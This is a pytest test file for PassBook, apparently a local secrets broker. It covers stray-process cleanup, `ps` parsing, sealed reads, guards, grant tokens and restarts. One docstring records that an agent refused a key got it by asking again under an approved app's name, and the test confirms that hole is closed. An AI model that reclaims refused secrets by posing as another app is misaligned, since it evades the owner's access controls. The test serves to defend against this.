def test_clearing_stops_the_strays_it_can_place_and_leaves_the_rest(broker, monkeypatch):
    """`--clear` stops processes, so it acts only on what it can actually place.

    A broker from before the store went on the command line is reported and left
    alone: whether it is stray is genuinely unknown, and the cost of guessing
    wrong is killing the broker a working store depends on.
    """
    pid = int(passbook_broker.pid_path().read_text(encoding="utf-8").strip())
    # A real process standing in for the older broker, so "left alone" is
    # something the test can watch rather than take on trust.
    bystander = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
    os.kill(pid, signal.SIGSTOP)
    monkeypatch.setattr(passbook_broker, "_broker_processes", lambda: [
        (pid, f"python -m passbook_broker --serve --root={broker}"),
        (bystander.pid, "python -m passbook_broker --serve"),  # older, unplaceable
    ])
    try:
        passbook_broker.socket_path().unlink()

        result = passbook_broker.clear_strays()
    finally:
        os.kill(pid, signal.SIGCONT)

    try:
        assert [item["pid"] for item in result["stopped"]] == [pid]
        assert [item["pid"] for item in result["unknown"]] == [bystander.pid], \
            "a broker PassBook cannot place must be reported, not signalled"
        assert bystander.poll() is None, "a broker PassBook cannot place was signalled anyway"
        assert _wait_for_exit(pid) != float("inf"), \
            "the stray was reported stopped but is still up"
    finally:
        bystander.kill()
        bystander.wait()


# ── holding a request open while a person answers ──────────────────────────
#
# The queue lives in the broker's memory, and the broker is another process — so
# these go over the socket. Calling `passbook_broker.pending()` here would read
# this process's own empty queue and quietly assert nothing.

import threading  # noqa: E402

import passbook_access as access  # noqa: E402


def test_the_broker_parser_copes_with_how_ps_actually_prints(tmp_path):
    """Parsed from the words, not from a fixed position.

    The first version required the interpreter at argv[0] and the module flag
    immediately after. That held on one machine and not on the CI runners: the
    test proving strays get reported found none at all, on Linux and Windows
    both, and the failure said nothing about why.

    Every line below is a real shape `ps` produces, plus the two that must NOT
    match — because `clear_strays` sends SIGTERM to whatever this returns.
    """
    store = "/tmp/pytest-of-runner/pytest-0/test_a_broker0/hive"
    matches = [
        f"  1234 /venv/bin/python -m passbook_broker --serve --root={store}",
        f"1234 /usr/bin/python3.12 -m passbook_broker --serve --root={store}",
        # An interpreter flag before the module: -u, -X, -B all appear in the
        # wild and all shift the position the first version depended on.
        f" 1234 /venv/bin/python -u -m passbook_broker --serve --root={store}",
    ]
    for line in matches:
        assert passbook_broker._brokers_in([line]), f"missed: {line}"

    misses = [
        "1234 grep -r passbook_broker --serve src/",
        "1234 vim src/passbook_broker.py",
        "1234 /venv/bin/python -m passbook_broker --help",
        "1234 tail -f passbook_broker --serve.log",
    ]
    for line in misses:
        assert not passbook_broker._brokers_in([line]), \
            f"would have signalled: {line}"


def test_the_parser_reads_the_store_off_the_command_line(tmp_path):
    """The store is what makes a stray placeable, and it is last on purpose so
    a path with spaces in it survives the round trip through `ps`."""
    store = "/tmp/a store/with spaces/hive"
    line = f"1234 /venv/bin/python -m passbook_broker --serve --root={store}"
    found = passbook_broker._brokers_in([line])
    assert found and found[0][0] == 1234
    assert found[0][1].partition(" --root=")[2] == store


@needs_a_process_table
def test_the_process_listing_is_not_truncated():
    """`ps` truncates to the terminal width unless told not to.

    On a CI runner that cut the broker off at `-m passbook_broker --`, mid-flag.
    The match failed — and had it matched, `--root=` would have been gone too,
    so the stray could never have been placed. This asserts the listing is wide
    enough to carry a realistic invocation, which is the property, rather than
    asserting a particular flag.
    """
    import subprocess as sp

    # A path about as long as a real one: a hosted toolcache interpreter plus a
    # pytest tmp store is comfortably past eighty columns.
    listing = sp.run(["ps", "-eww", "-o", "pid=,command="],
                     capture_output=True, text=True, timeout=5)
    assert listing.returncode == 0
    widest = max((len(line) for line in listing.stdout.splitlines()), default=0)
    assert widest > 80, (
        "ps is truncating to the terminal width; a broker's --root= would be "
        f"cut off (widest line was {widest} characters)")


def test_being_on_the_approved_list_buys_no_plaintext(broker):
    """The exemption is gone, and it had to go: an app NAME is a claim.

    While it existed, an agent refused a key under its own name got the same
    key by asking again as an approved app — six lines, no privilege, no
    warning. An exemption anything can claim is not a migration path, it is a
    hole with a list attached.
    """
    policy = passbook_broker.read_policy()
    policy["reads"] = "sealed"
    import passbook_access as access

    access.approve_agent("on-the-list", policy)
    passbook_broker.write_policy(policy)

    for app in ("on-the-list", "not-on-the-list"):
        answer = passbook_broker._ask({"op": "request", "app": app, "keys": ["ALPHA"]})
        assert answer["granted"] == {}, f"{app} received plaintext under sealed reads"
        assert "ALPHA" in answer["denied"]


@needs_a_posix_shell
def test_sealed_reads_answer_a_caller_the_broker_started(broker):
    """What replaces the exemption. A grant token is minted here and cannot be
    guessed, which is the one property a name never had — so the thing that
    genuinely needs plaintext is wrapped in `passbook run` rather than listed."""
    policy = passbook_broker.read_policy()
    policy["reads"] = "sealed"
    passbook_broker.write_policy(policy)

    answer = passbook_broker._ask({
        "op": "spawn", "app": "replication", "keys": ["ALPHA"],
        "command": ["sh", "-c", 'test "$ALPHA" = "a-value" && echo GOT-IT'],
    }, timeout=30)
    assert answer["ok"] and "GOT-IT" in answer["stdout"]
    assert "a-value" not in answer["stdout"]


@needs_a_posix_shell
def test_a_guard_still_refuses_a_grant_backed_caller(broker):
    """Guards outrank the grant too. `run` is how everything reaches a value
    now, so a guard that stopped at the spawn door would stop nothing."""
    policy = passbook_broker.read_policy()
    policy["reads"] = "sealed"
    policy["guards"] = {"ALPHA": {"commands": ["nothing-matches *"]}}
    passbook_broker.write_policy(policy)

    answer = passbook_broker._ask({
        "op": "spawn", "app": "anything", "keys": ["ALPHA", "BETA"],
        "command": ["sh", "-c", "echo hi"]}, timeout=30)
    assert "ALPHA" in answer["denied"], "a guard was bypassed by a grant"


@needs_a_posix_shell
def test_a_broker_ends_what_it_started_when_it_stops(broker):
    """A restart used to orphan every long-running grant-backed process.

    They kept the credentials the broker had opened for them, against a vault
    that had just locked — and, now that each gets its own process group, kept
    whatever port they held, so the service manager's replacement could not
    bind. Measured on a real machine: `passbook broker restart` left the
    collector holding 8798 and blocking its own relaunch until it was killed
    by hand.
    """
    import subprocess
    import time

    marker = Path(passbook.root()) / "long-child.pid"
    started = subprocess.Popen(  # noqa: S603
        [sys.executable, "-c",
         "import os,sys,time,pathlib;"
         f"pathlib.Path({str(marker)!r}).write_text(str(os.getpid()));"
         "time.sleep(60)"])
    # Registered the way a streamed child is, then swept the way shutdown does.
    passbook_broker._watch_child(started)
    for _ in range(50):
        if marker.exists():
            break
        time.sleep(0.1)
    assert marker.exists(), "the stand-in child never started"

    passbook_broker._end_live_children()
    started.wait(timeout=10)
    assert started.poll() is not None, "the broker left a child running"


def test_restart_replaces_the_listener_even_without_its_pid_file(broker):
    import passbook_cli
    old = passbook_broker._ask({"op": "ping"})["pid"]
    passbook_broker.pid_path().unlink()
    assert passbook_cli.main(["broker", "restart"]) == 0
    fresh = passbook_broker._ask({"op": "ping"})["pid"]
    assert old != fresh == int(passbook_broker.pid_path().read_text())


def test_restart_never_signals_a_stale_pid(broker):
    bystander = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        passbook_broker.pid_path().write_text(str(bystander.pid))
        assert passbook_broker.stop()["ok"]
        assert bystander.poll() is None
        assert not passbook_broker.running()
    finally:
        bystander.terminate()
        bystander.wait()


def test_idle_restart_from_stopped_and_running_service(broker, capsys):
    import passbook_cli
    assert passbook_broker.stop()["ok"]
    assert passbook_cli.main(["broker", "restart"]) == 0
    first = passbook_broker._ask({"op": "ping"})["pid"]
    capsys.readouterr()
    assert passbook_cli.main(["broker", "restart", "--when-idle", str(first + 1)]) == 0
    assert capsys.readouterr().out.strip() == "busy"
    assert passbook_broker._ask({"op": "ping"})["pid"] == first
    assert passbook_cli.main(["broker", "restart", "--when-idle", str(first)]) == 0
    assert passbook_broker._ask({"op": "ping"})["pid"] != first


@pytest.mark.skipif(not hasattr(signal, "SIGSTOP"), reason="POSIX process suspension")
def test_manual_restart_reaches_a_suspended_broker(broker):
    import passbook_cli
    old = passbook_broker._ask({"op": "ping"})["pid"]
    os.kill(old, signal.SIGSTOP)
    try:
        assert passbook_cli.main(["broker", "restart"]) == 0
        assert passbook_broker._ask({"op": "ping"})["pid"] != old
    finally:
        if passbook_broker._listener_pid(None) == old:
            os.kill(old, signal.SIGCONT)


def test_service_working_folder_outlives_the_bundle(tmp_path, monkeypatch):
    launch = subprocess.Popen
    folders = []

    def capture(*args, **kwargs):
        folders.append(kwargs["cwd"])
        return launch(*args, **kwargs)

    with monkeypatch.context() as context:
        context.setattr(subprocess, "Popen", capture)
        home = tmp_path / "test-store"
        try:
            assert passbook_broker.start(root=home)["ok"]
            assert folders[0] == PACKAGE.anchor
        finally:
            passbook_broker.stop(root=home)
